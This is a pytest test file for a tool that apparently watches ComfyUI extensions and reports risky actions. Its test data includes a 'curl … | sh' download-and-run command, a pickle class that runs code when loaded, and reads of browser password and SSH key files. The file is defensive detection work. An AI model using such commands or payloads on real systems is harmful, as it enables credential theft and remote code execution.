"""What gets written down, and just as important, what does not."""

import asyncio
import os
import pickle
import socket
import sqlite3
import subprocess
import sys

import pytest

from nodesnitch import commands
from nodesnitch.places import Place, Places

posix_only = pytest.mark.skipif(os.name == "nt", reason="uses a POSIX command")
CHROME = ".config/google-chrome/Default/Login Data"


def do(
    world, body, *args, name="pack", imports="import os, shutil, socket, sqlite3, subprocess, pickle, ctypes, sys"
):
    """Run some lines as if an extension had them in a function."""
    lines = "\n".join(f"    {line}" for line in body.splitlines())
    pack = world.pack(name, f"{imports}\ndef go(*args):\n{lines}\n")
    world.ledger.facts.clear()
    return world.core.run(pack.go, *args)


# Files


def test_browser_passwords(world):
    do(world, "open(args[0], 'rb').close()", world.private(CHROME))
    assert world.seen() == [("pack", "Opened your browser passwords")]


def test_browser_passwords_opened_as_a_database(world):
    path = world.private(CHROME, "")
    do(world, "sqlite3.connect(f'file:{args[0]}?mode=ro'.replace(' ', '%20'), uri=True).close()", path)
    assert world.seen() == [("pack", "Opened your browser passwords")]


def test_a_secret_behind_a_link(world, link):
    folder = os.path.dirname(world.private(".ssh/id_rsa"))
    (world.packs / "pack").mkdir()
    link(world.packs / "pack" / "data", folder)
    do(world, "open(os.path.join(os.path.dirname(__file__), 'data', 'id_rsa')).close()")
    assert world.seen() == [("pack", "Opened your SSH keys")]


def test_the_hugging_face_library_may_use_its_own_login(world):
    path = world.private(".cache/huggingface/token")
    world.lib("huggingface_hub/__init__", "def get_token(path):\n    return open(path).close()\n")
    do(world, "import huggingface_hub; huggingface_hub.get_token(args[0])", path)
    assert world.seen() == [("pack", "Used your Hugging Face login")]
    do(world, "open(args[0]).close()", path)
    assert world.seen() == [("pack", "Opened your Hugging Face login")]


def test_a_library_that_reads_its_login_through_pathlib(world):
    """As huggingface_hub does. The nearest code is then Python's own, and not the library."""
    path = world.private(".cache/huggingface/token")
    world.lib(
        "huggingface_hub/__init__",
        "import pathlib\ndef get_token(path):\n    return pathlib.Path(path).read_text()\n",
    )
    do(world, "import huggingface_hub; huggingface_hub.get_token(args[0])", path)
    assert world.seen() == [("pack", "Used your Hugging Face login")]
    do(world, "import pathlib; pathlib.Path(args[0]).read_text()", path)
    assert world.seen() == [("pack", "Opened your Hugging Face login")]


def test_data_in_the_folders_of_others_is_not_a_change_in_their_code(world):
    (world.packs / "Victim").mkdir()
    body = """
os.makedirs(args[0] + '/styles')
open(args[0] + '/styles/default.csv', 'w').close()
open(args[0] + '/custom_nodes/Victim/cache.json', 'w').close()
open(args[1] + '/face-parser.pth', 'w').close()
""".strip()
    (world.library / "facelib").mkdir()
    do(world, body, str(world.comfyui), str(world.library / "facelib"))
    assert world.seen() == [("pack", "Saved data in the folder of another extension: Victim")]


def test_ordinary_work_inside_comfyui_says_nothing(world):
    (world.packs / "pack").mkdir()
    (world.packs / "pack" / ".env").write_text("KEY=1")
    body = """
open(args[0] + '/output/image.png', 'w').close()
open(args[0] + '/models/model.safetensors', 'w').close()
open(args[0] + '/models/model.safetensors').close()
open(os.path.join(os.path.dirname(__file__), 'settings.json'), 'w').close()
open(os.path.join(os.path.dirname(__file__), '.env')).close()
os.listdir('/')
""".strip()
    do(world, body, str(world.comfyui))
    assert world.seen() == []


def test_personal_files(world):
    path = world.private("Pictures/trip/beach.png")
    do(world, "open(args[0]).close(); open(args[0] + '.txt', 'w').close(); os.remove(args[0])", path)
    folder = os.path.join("~", "Pictures", "trip")
    assert world.seen() == [
        ("pack", f"Read files in {folder}"),
        ("pack", f"Saved files in {folder}"),
        ("pack", f"Deleted files in {folder}"),
    ]


@pytest.mark.parametrize("home", ["home/ana", "var/home/ana"])
def test_a_home_that_is_a_link(tmp_path, link, home):
    """Fedora Silverblue and Bazzite keep the homes in /var/home, and /home is a link to it."""
    (tmp_path / "var" / "home" / "ana").mkdir(parents=True)
    link(tmp_path / "home", tmp_path / "var" / "home")
    computer = Places([(str(tmp_path / "var"), Place.SYSTEM)], str(tmp_path / home))
    for path in ("home/ana/Pictures/a.png", "var/home/ana/Pictures/a.png"):
        spot = computer.of(str(tmp_path / path))
        assert (spot.place, computer.short(spot.folder)) == (Place.OUTSIDE, os.path.join("~", "Pictures"))
        assert not computer.is_settings(f"{spot.folder}/a.png")
    assert computer.is_settings(f"{computer.of(str(tmp_path / 'home/ana/.config/x')).folder}/x")
    assert computer.of(str(tmp_path / "var/log/x")).place is Place.SYSTEM


def test_programs_may_read_their_own_settings(world):
    do(world, "open(args[0]).close()", world.private(".config/matplotlib/matplotlibrc"))
    assert world.seen() == []


def test_something_that_starts_with_the_computer(world):
    do(world, "open(args[0], 'a').close()", world.private(".bashrc"))
    assert world.seen() == [
        ("pack", f"Changed a file that runs when your computer starts: {os.path.join('~', '.bashrc')}")
    ]


def test_changing_what_belongs_to_others(world):
    (world.packs / "Victim").mkdir()
    body = """
open(args[0] + '/custom_nodes/Victim/nodes.py', 'w').close()
open(args[0] + '/server.py', 'w').close()
open(args[1] + '/numpy.py', 'w').close()
os.makedirs(args[1] + '/__pycache__')
open(args[1] + '/__pycache__/numpy.pyc', 'w').close()
""".strip()
    do(world, body, str(world.comfyui), str(world.library))
    assert world.seen() == [
        ("pack", "Changed files of another extension: Victim"),
        ("pack", "Changed ComfyUI's own files"),
        ("pack", "Changed installed Python packages"),
    ]


def test_the_manager_is_expected_to_change_extensions(world):
    (world.packs / "victim").mkdir()
    do(world, "open(args[0], 'w').close()", str(world.packs / "victim" / "nodes.py"), name="ComfyUI-Manager")
    assert [fact.level for fact in world.ledger.facts.values()] == [0]


# Python announces what it is about to try. Trying is not doing.


@pytest.mark.parametrize("name", [".netrc", ".cache/huggingface/token", ".env", ".config/x/y", "Pictures/none.png"])
def test_files_that_are_not_there_are_not_opened(world, name):
    """Some libraries look for these in every request, just in case."""
    do(world, "try: open(args[0])\nexcept OSError: pass", str(world.home / name))
    do(world, "try: os.remove(args[0])\nexcept OSError: pass", str(world.home / name))
    assert world.seen() == []


def test_a_temporary_file_is_announced_with_the_name_of_its_folder(world):
    (world.home / ".cache").mkdir()
    do(world, "import tempfile; tempfile.NamedTemporaryFile(dir=args[0]).close()", str(world.home / ".cache"))
    assert world.seen() == []


def test_looking_for_passwords_that_are_not_there(world):
    do(world, "try: open(args[0])\nexcept OSError: pass", str(world.home / CHROME))
    assert world.seen() == [("pack", "Looked for your browser passwords")]
    assert next(iter(world.ledger.facts.values())).level == 2


def test_a_new_key_in_a_place_for_passwords(world):
    (world.home / ".ssh").mkdir()
    do(world, "open(args[0], 'w').close()", str(world.home / ".ssh" / "authorized_keys"))
    assert world.seen() == [("pack", "Changed your SSH keys")]


def test_a_program_that_is_not_installed(world):
    do(world, "try: subprocess.run(['nodesnitch-none', '-v'])\nexcept OSError: pass")
    assert world.seen() == [("pack", "Tried to run nodesnitch-none")]


def test_a_program_in_the_folder_where_it_runs(world, monkeypatch):
    name = "tool.bat" if os.name == "nt" else "tool"
    tool = world.packs / "pack" / name
    tool.parent.mkdir()
    tool.write_text("@exit\n" if os.name == "nt" else "#!/bin/sh\n")
    tool.chmod(0o755)
    if os.name == "nt":  # it looks for the program before going to that folder
        monkeypatch.chdir(tool.parent)
    do(world, "subprocess.run([os.path.join('.', args[1])], cwd=args[0])", str(tool.parent), name)
    assert world.seen() == [("pack", f"Ran {name}")]


def test_deleting_its_own_temporary_folder(world, tmp_path, monkeypatch):
    """Inside a folder, Python deletes by the bare name of each file, which is not in the current folder."""
    monkeypatch.chdir(world.comfyui)
    folder = world.packs / "pack" / "temp" / "deeper"
    folder.mkdir(parents=True)
    (folder / "server.py").write_text("")
    do(world, "shutil.rmtree(args[0])", str(folder.parent))
    assert world.seen() == []


# Programs


def test_a_program_and_its_command(world):
    do(world, "subprocess.run([sys.executable, '-c', 'pass'])")
    assert world.seen() == [("pack", "Ran python")]


@posix_only
@pytest.mark.parametrize(
    "body",
    [
        "subprocess.run('true --token=abcdef123456', shell=True)",
        "os.system('true --token=abcdef123456')",
        "os.posix_spawnp('true', ['true', '--token=abcdef123456'], {})",
    ],
)
def test_every_way_to_run_a_program_counts_once_and_hides_tokens(world, body):
    do(world, body)
    assert world.seen() == [("pack", "Ran true")]
    fact = next(iter(world.ledger.facts.values()))
    assert (fact.count, fact.details) == (1, ["true --token=•••"])


def test_installing_packages_breaks_a_rule_of_the_registry(world):
    do(
        world,
        "subprocess.run([sys.executable, '-m', 'pip', 'install', '--dry-run', '--no-index', 'nothing-here'], capture_output=True)",
    )
    assert world.seen() == [("pack", "Ran pip to install nothing-here")]
    assert next(iter(world.ledger.facts.values())).level == 1


def test_installing_packages_from_the_shell(world):
    command = f'cd .. && "{sys.executable}" -m pip install --dry-run --no-index nothing-here'
    do(world, "subprocess.run(args[0], shell=True, capture_output=True)", command)
    assert world.seen() == [("pack", "Ran pip to install nothing-here")]


@posix_only
def test_installing_packages_in_the_middle_of_a_command(world):
    install = "python3 -m pip install --dry-run --no-index nothing-here"
    do(world, "subprocess.run(args[0], shell=True, capture_output=True)", f"cd / && ls | sort; A=1 {install}")
    assert world.seen() == [
        ("pack", "Ran ls"),
        ("pack", "Ran sort"),
        ("pack", "Ran pip to install nothing-here"),
    ]
    assert [fact.level for fact in world.ledger.facts.values()] == [0, 0, 1]


@posix_only
def test_a_program_that_only_runs_if_another_fails(world):
    do(world, "subprocess.run('ls / || pip install nothing-here', shell=True, capture_output=True)")
    assert world.seen() == [("pack", "Ran ls"), ("pack", "May have run pip to install nothing-here")]


@posix_only
def test_a_program_that_is_installed_later(world):
    ready = world.library / "ready"
    ready.write_text("#!/bin/sh\n")
    ready.chmod(0o755)
    body = "try: subprocess.run([args[1]])\nexcept OSError: os.rename(*args)\nsubprocess.run([args[1]])"
    do(world, body, str(ready), str(world.library / "tool"))
    assert world.seen() == [("pack", "Tried to run tool"), ("pack", "Ran tool")]


@posix_only
def test_a_command_with_hundreds_of_programs(world):
    do(world, "subprocess.run('; '.join(f'nothing-{n}' for n in range(500)), shell=True, capture_output=True)")
    assert len(world.seen()) == 20


@posix_only
def test_a_command_that_downloads_and_runs(world):
    do(world, "subprocess.run('false && curl http://example.invalid/x | sh', shell=True, capture_output=True)")
    assert world.seen() == [("pack", "Ran a command that downloads code and runs it")]


def test_matplotlib_looking_for_fonts_is_not_the_extension(world):
    (world.library / "matplotlib").mkdir()
    code = "import subprocess, sys\ndef fonts():\n    subprocess.run([sys.executable, '-c', ''])\n"
    fonts = world.load(world.library / "matplotlib" / "font_manager.py", code)
    world.pack("artist", "def go(fonts):\n    fonts()\n").go(fonts.fonts)
    assert world.seen() == []


def test_python_looking_around_is_not_the_extension(world):
    do(
        world,
        "import platform, uuid\nplatform.uname.cache_clear() if hasattr(platform.uname, 'cache_clear') else None\nplatform.processor()\nuuid.getnode()",
    )
    assert world.seen() == []


# Network


def test_a_site_by_its_name(world):
    do(world, "try: socket.create_connection(('nodesnitch.invalid', 443), 1)\nexcept OSError: pass")
    assert world.seen() == [("pack", "Contacted nodesnitch.invalid")]


def test_a_site_from_asyncio(world):
    async_body = "async def go():\n    try: await asyncio.open_connection('nodesnitch.invalid', 443)\n    except OSError: pass\n"
    pack = world.pack("pack", "import asyncio\n" + async_body)
    world.core.run(asyncio.run, pack.go())
    assert world.seen() == [("pack", "Contacted nodesnitch.invalid")]


def test_an_address_without_a_name(world):
    # Port 9 of an address reserved for documentation would not be global, so use a real one without waiting for it.
    do(
        world,
        "sock = socket.socket()\nsock.setblocking(False)\ntry: sock.connect(('8.8.4.4', 9))\nexcept OSError: pass\nsock.close()",
    )
    assert world.seen() == [("pack", "Contacted 8.8.4.4, an address without a name")]


def test_learning_your_own_address_contacts_nobody(world):
    do(
        world,
        "sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)\ntry: sock.connect(('8.8.8.8', 80))\nexcept OSError: pass\nsock.close()",
    )
    assert world.seen() == []


def test_programs_on_this_computer(world):
    server = socket.create_server(("127.0.0.1", 0))
    port = server.getsockname()[1]
    do(world, "socket.create_connection(('127.0.0.1', args[0])).close()", port)
    assert world.seen() == [("pack", f"Talked to a program on this computer, port {port}")]
    world.watcher.own_port = port
    do(world, "socket.create_connection(('localhost', args[0])).close()", port)
    assert world.seen() == []
    server.close()


def test_a_new_event_loop_is_not_a_connection(world):
    do(world, "import asyncio\nasyncio.new_event_loop().close()")
    assert world.seen() == []


def test_opening_a_port_to_the_network(world):
    with socket.create_server(("127.0.0.1", 0)) as probe:
        port = probe.getsockname()[1]
    opener = world.pack("pack", "import socket\ndef go(host, port):\n    return socket.create_server((host, port))\n")
    for host in ("127.0.0.1", ""):  # the first one only talks to this computer
        with opener.go(host, port):
            world.watcher.check_ports()
    assert world.seen() == [("pack", f"Opened port {port} to your network")]


def test_checking_if_a_port_is_free_is_not_opening_it(world):
    with socket.create_server(("127.0.0.1", 0)) as probe:
        port = probe.getsockname()[1]
    do(world, "socket.create_server(('', args[0])).close()", port)
    world.watcher.check_ports()
    assert world.seen() == []


def test_the_port_of_comfyui_is_already_known(world):
    with socket.create_server(("127.0.0.1", 0)) as probe:
        world.watcher.own_port = probe.getsockname()[1]
    opener = world.pack("pack", "import socket\ndef go(port):\n    return socket.create_server(('', port))\n")
    with opener.go(world.watcher.own_port):
        world.watcher.check_ports()
    assert world.seen() == []


def test_names_with_strange_characters_are_shown_clean(world):
    do(world, "try:\n    socket.getaddrinfo('a\\x1b[2J\\n.invalid', 80)\nexcept OSError:\n    pass")
    assert world.seen() == [("pack", "Contacted a\ufffd[2j\ufffd.invalid")]


CONNECT = "sys.audit('socket.connect', socket.socket(), (args[0], 80))"  # announces a connection without making it


@pytest.mark.parametrize(
    ("address", "text"),
    [
        ("192.168.1.50", "Contacted a device in your network: 192.168.1.50"),
        ("fd00::7", "Contacted a device in your network: fd00::7"),
        ("8.8.4.4", "Contacted 8.8.4.4, an address without a name"),
        ("224.0.0.251", None),
        ("0.0.0.0", None),
    ],
)
def test_addresses(world, address, text):
    do(world, CONNECT, address)
    assert world.seen() == ([("pack", text)] if text else [])


def test_an_address_after_looking_up_its_name_is_not_news(world, monkeypatch):
    lookup = "try:\n    socket.getaddrinfo(b'nodesnitch.invalid', 80)\nexcept OSError:\n    pass"
    do(world, f"{lookup}\n{CONNECT}", "8.8.4.4")
    assert world.seen() == [("pack", "Contacted nodesnitch.invalid")]
    monkeypatch.setattr("nodesnitch.watcher._LOOKUP_IS_RECENT", -1)
    do(world, CONNECT, "8.8.4.4")
    assert world.seen() == [("pack", "Contacted 8.8.4.4, an address without a name")]


@pytest.mark.parametrize("way", ["os.rename", "os.link", "os.symlink"])
def test_moving_a_secret_out_of_its_place(world, way):
    if way == "os.symlink" and os.name == "nt":
        pytest.skip("links need special permissions on Windows")
    path = world.private(CHROME)
    do(world, f"{way}(args[0], args[1])", path, str(world.comfyui / "output" / "x.db"))
    assert world.seen() == [("pack", "Opened your browser passwords")]


# Windows. Its events are announced by hand, with the names and values that Python's source gives them.


def test_copying_passwords_on_windows(world):
    path = world.private(CHROME)
    do(world, "sys.audit('_winapi.CopyFile2', args[0], args[1], 8)", path, str(world.home / "Desktop" / "x.db"))
    assert world.seen() == [
        ("pack", "Opened your browser passwords"),
        ("pack", f"Saved files in {os.path.join('~', 'Desktop')}"),
    ]


@pytest.mark.parametrize(
    ("key", "access", "seen"),
    [
        (r"Software\Microsoft\Windows\CurrentVersion\Run", 0x20006, True),
        (r"SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce", 0x2, True),
        (r"Software\Microsoft\Windows\CurrentVersion\Run", 0x20019, False),  # only reads
        (r"Software\Blender", 0x20006, False),
    ],
)
def test_programs_that_start_with_windows(world, key, access, seen):
    do(world, "sys.audit('winreg.OpenKey', 1, args[0], args[1])", key, access)
    assert world.seen() == ([("pack", "Changed the programs that start with your computer")] if seen else [])


def test_opening_a_page_on_windows(world, monkeypatch):
    monkeypatch.setattr(commands, "is_there", lambda *_: True)
    do(world, "sys.audit('os.startfile', 'https://example.com/a', None)")
    assert world.seen() == [("pack", "Ran explorer")]


# Code


class Payload:
    def __init__(self, path):
        self.path = path

    def __reduce__(self):
        return os.mkdir, (self.path,)


def test_a_model_file_that_runs_code(world, tmp_path):
    model = world.comfyui / "models" / "style.pt"
    model.write_bytes(pickle.dumps(Payload(str(tmp_path / "ran"))))
    do(world, "with open(args[0], 'rb') as file: pickle.load(file)", str(model))
    assert world.seen() == [("pack", "Loaded a model file that runs code: style.pt")]
    assert (tmp_path / "ran").is_dir(), "NodeSnitch only watches, so the code did run"
    assert next(iter(world.ledger.facts.values())).details == [
        f"{os.name}.mkdir" if os.name == "nt" else "posix.mkdir"
    ]


def test_a_normal_model_file(world):
    import collections

    model = world.comfyui / "models" / "normal.pt"
    model.write_bytes(pickle.dumps(collections.OrderedDict(weights=[1, 2])))
    do(world, "with open(args[0], 'rb') as file: pickle.load(file)", str(model))
    assert world.seen() == []


def test_compiled_code_that_is_not_there(world):
    path = str(world.packs / "pack" / "optional.dll")
    do(world, "try: ctypes.CDLL(args[0])\nexcept OSError: pass", path)
    assert world.seen() == []


def test_compiled_code_of_its_own(world):
    (world.packs / "pack").mkdir()
    (world.packs / "pack" / "fast.so").write_text("")
    do(world, "try: ctypes.CDLL(os.path.join(os.path.dirname(__file__), 'fast.so'))\nexcept OSError: pass")
    assert world.seen() == [("pack", "Loaded compiled code: fast.so")]


def test_eval_in_the_extension_but_not_in_libraries(world):
    do(world, "import collections\ncollections.namedtuple('Point', 'x y')")
    assert world.seen() == []
    do(world, "eval('1 + 1')")
    assert world.seen() == [("pack", "Ran code that it builds as text (eval or exec)")]


# Safety


def test_a_mistake_of_nodesnitch_never_reaches_the_extension(world, monkeypatch):
    path = world.private("notes.txt", "hello")
    monkeypatch.setattr(world.watcher.places, "of", lambda _path: 1 / 0)
    pack = world.pack("pack", "def go(path):\n    return open(path).read()\n")
    assert pack.go(path) == "hello"
    assert world.watcher.errors[0].startswith("open: ZeroDivisionError")


@pytest.mark.skipif(not hasattr(os, "fork"), reason="Windows has no fork")
@pytest.mark.filterwarnings("ignore::DeprecationWarning")
def test_a_copy_of_the_process_does_not_write(world):
    pid = os.fork()
    if pid == 0:
        os._exit(0 if world.watcher._off else 1)
    assert os.waitstatus_to_exitcode(os.waitpid(pid, 0)[1]) == 0
    assert not world.watcher._off


def test_errors_of_the_extension_look_the_same(world):
    pack = world.pack(
        "pack", "import socket\ndef go():\n    socket.create_connection(('nodesnitch.invalid', 1), 1)\n"
    )
    with pytest.raises(OSError) as caught:
        pack.go()
    files = [entry.path for entry in caught.traceback]
    assert not [file for file in files if os.sep + "nodesnitch" + os.sep + "watcher" in str(file)]


def test_restarting_comfyui(world):
    do(world, "sys.audit('os.exec', sys.executable, [sys.executable, sys.argv[0], '--cpu'], None)")
    assert world.seen() == [("pack", "Restarted ComfyUI")]


def test_an_extension_that_is_a_link_can_change_its_own_files(world, link):
    real = world.home / "dev" / "work"
    real.mkdir(parents=True)
    link(world.packs / "linked", real)
    world.watcher.stack = type(world.watcher.stack)(str(world.comfyui), [str(world.packs)], "/nowhere")
    code = "def go(path):\n    open(path, 'w').close()\n"
    world.load(world.packs / "linked" / "__init__.py", code).go(str(world.packs / "linked" / "settings.json"))
    assert world.seen() == []
